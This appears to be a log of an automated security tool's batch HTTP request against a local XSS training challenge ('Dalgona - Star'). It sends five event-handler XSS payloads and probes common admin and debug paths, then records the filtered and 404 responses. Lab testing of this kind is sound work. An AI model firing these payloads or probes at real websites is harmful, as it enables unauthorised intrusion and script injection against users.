# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-6
- **Identifier**: fallback_probe_events_paths
- **Call ID**: 3KXZOosFcTs0fx19GHkHm7RC1I7

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32791
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=%3Cinput+onfocus%3Dalert%28%27XSS%27%29+autofocus%3E
    /page?name=%3Cdetails+open+ontoggle%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Cmarquee+onstart%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Cselect+onchange%3Dalert%28%27XSS%27%29+autofocus%3E
    /page?name=%3Cinput+oninput%3Dalert%28%27XSS%27%29%3E
    /api/
    /debug/
    /admin/
    /robots.txt
redirect-times: 0
regexp-match: Sorry you can't use|flag|success|XSS|Not Found
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 9
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/9] /page?name=%3Cinput+oninput%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 806 bytes
[info] [3/9] /page?name=%3Cmarquee+onstart%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 806 bytes
[info] [2/9] /page?name=%3Cdetails+open+ontoggle%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 806 bytes
[info] [4/9] /page?name=%3Cselect+onchange%3Dalert%28%27XSS%27%29+autofocus%3E -> Status: 200, Size: 806 bytes
[info] [1/9] /page?name=%3Cinput+onfocus%3Dalert%28%27XSS%27%29+autofocus%3E -> Status: 200, Size: 806 bytes
[info] [6/9] /api/ -> Status: 404, Size: 232 bytes
[info] [7/9] /debug/ -> Status: 404, Size: 232 bytes
[info] [8/9] /admin/ -> Status: 404, Size: 232 bytes
[info] [9/9] /robots.txt -> Status: 404, Size: 232 bytes
[info] === Batch Request Summary ===
[info] Total: 9, Success: 9, Filtered: 0, Errors: 0
[info] Request #5: Found regexp 'Sorry you can't use|flag|success|XSS|Not Found' in response
[info] Request #3: Found regexp 'Sorry you can't use|flag|success|XSS|Not Found' in response
[info] Request #2: Found regexp 'Sorry you can't use|flag|success|XSS|Not Found' in response
[info] Request #4: Found regexp 'Sorry you can't use|flag|success|XSS|Not Found' in response
[info] Request #1: Found regexp 'Sorry you can't use|flag|success|XSS|Not Found' in response
[info] Request #6: Found regexp 'Sorry you can't use|flag|success|XSS|Not Found' in response
[info] Request #6: Found regexp 'Sorry you can't use|flag|success|XSS|Not Found' in response
[info] Request #7: Found regexp 'Sorry you can't use|flag|success|XSS|Not Found' in response
[info] Request #7: Found regexp 'Sorry you can't use|flag|success|XSS|Not Found' in response
[info] Request #8: Found regexp 'Sorry you can't use|flag|success|XSS|Not Found' in response
[info] Request #8: Found regexp 'Sorry you can't use|flag|success|XSS|Not Found' in response
[info] Request #9: Found regexp 'Sorry you can't use|flag|success|XSS|Not Found' in response
[info] Request #9: Found regexp 'Sorry you can't use|flag|success|XSS|Not Found' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2404809603.txt
[info] === Batch HTTP Request Results ===
Total Requests: 9
Successful: 9
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?name=%3Cinput+oninput%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 806 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 08:04:03 GMT
Content-Length: 806


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '''</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [Sorry you can't use|flag|success|XSS|Not Found]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: '''</div>
                                                       ^~~~~~~~~~~~~~~~~~~~         
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>


--- Request #3 ---
Path: /page?name=%3Cmarquee+onstart%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 806 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 08:04:03 GMT
Content-Length: 806


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '''</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [Sorry you can't use|flag|success|XSS|Not Found]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: '''</div>
                                                       ^~~~~~~~~~~~~~~~~~~~         
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>


--- Request #2 ---
Path: /page?name=%3Cdetails+open+ontoggle%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 806 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 08:04:03 GMT
Content-Length: 806


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '''</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [Sorry you can't use|flag|success|XSS|Not Found]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: '''</div>
                                                       ^~~~~~~~~~~~~~~~~~~~         
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>


--- Request #4 ---
Path: /page?name=%3Cselect+onchange%3Dalert%28%27XSS%27%29+autofocus%3E
Status: 200
Size: 806 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 08:04:03 GMT
Content-Length: 806


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '''</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [Sorry you can't use|flag|success|XSS|Not Found]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: '''</div>
                                                       ^~~~~~~~~~~~~~~~~~~~         
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>


--- Request #1 ---
Path: /page?name=%3Cinput+onfocus%3Dalert%28%27XSS%27%29+autofocus%3E
Status: 200
Size: 806 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 08:04:03 GMT
Content-Length: 806


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '''</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [Sorry you can't use|flag|success|XSS|Not Found]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: '''</div>
                                                       ^~~~~~~~~~~~~~~~~~~~         
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>


--- Request #6 ---
Path: /api/
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 08:04:03 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


Regexp Match [Sorry you can't use|flag|success|XSS|Not Found]:
   5 | Content-Length: 232
   6 | 
   7 | <!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
   8 > <title>404 Not Found</title>
                   ^~~~~~~~~~      
   9 | <h1>Not Found</h1>
  10 | <p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>
  11 | 


Regexp Match [Sorry you can't use|flag|success|XSS|Not Found]:
   6 | 
   7 | <!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
   8 | <title>404 Not Found</title>
   9 > <h1>Not Found</h1>
            ^~~~~~~~~~   
  10 | <p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>
  11 | 


--- Request #7 ---
Path: /debug/
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 08:04:03 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


Regexp Match [Sorry you can't use|flag|success|XSS|Not Found]:
   5 | Content-Length: 232
   6 | 
   7 | <!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
   8 > <title>404 Not Found</title>
                   ^~~~~~~~~~      
   9 | <h1>Not Found</h1>
  10 | <p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>
  11 | 


Regexp Match [Sorry you can't use|flag|success|XSS|Not Found]:
   6 | 
   7 | <!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
   8 | <title>404 Not Found</title>
   9 > <h1>Not Found</h1>
            ^~~~~~~~~~   
  10 | <p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>
  11 | 


--- Request #8 ---
Path: /admin/
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 08:04:03 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


Regexp Match [Sorry you can't use|flag|success|XSS|Not Found]:
   5 | Content-Length: 232
   6 | 
   7 | <!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
   8 > <title>404 Not Found</title>
                   ^~~~~~~~~~      
   9 | <h1>Not Found</h1>
  10 | <p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>
  11 | 


Regexp Match [Sorry you can't use|flag|success|XSS|Not Found]:
   6 | 
   7 | <!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
   8 | <title>404 Not Found</title>
   9 > <h1>Not Found</h1>
            ^~~~~~~~~~   
  10 | <p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>
  11 | 


--- Request #9 ---
Path: /robots.txt
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 08:04:03 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


Regexp Match [Sorry you can't use|flag|success|XSS|Not Found]:
   5 | Content-Length: 232
   6 | 
   7 | <!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
   8 > <title>404 Not Found</title>
                   ^~~~~~~~~~      
   9 | <h1>Not Found</h1>
  10 | <p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>
  11 | 


Regexp Match [Sorry you can't use|flag|success|XSS|Not Found]:
   6 | 
   7 | <!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
   8 | <title>404 Not Found</title>
   9 > <h1>Not Found</h1>
            ^~~~~~~~~~   
  10 | <p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>
  11 | 



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?name=%3Cinput+oninput%3Dalert%28%27XSS%...   200      806       
[info] 3      /page?name=%3Cmarquee+onstart%3Dalert%28%27XS...   200      806       
[info] 2      /page?name=%3Cdetails+open+ontoggle%3Dalert%2...   200      806       
[info] 4      /page?name=%3Cselect+onchange%3Dalert%28%27XS...   200      806       
[info] 1      /page?name=%3Cinput+onfocus%3Dalert%28%27XSS%...   200      806       
[info] 6      /api/                                              404      232       
[info] 7      /debug/                                            404      232       
[info] 8      /admin/                                            404      232       
[info] 9      /robots.txt                                        404      232       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
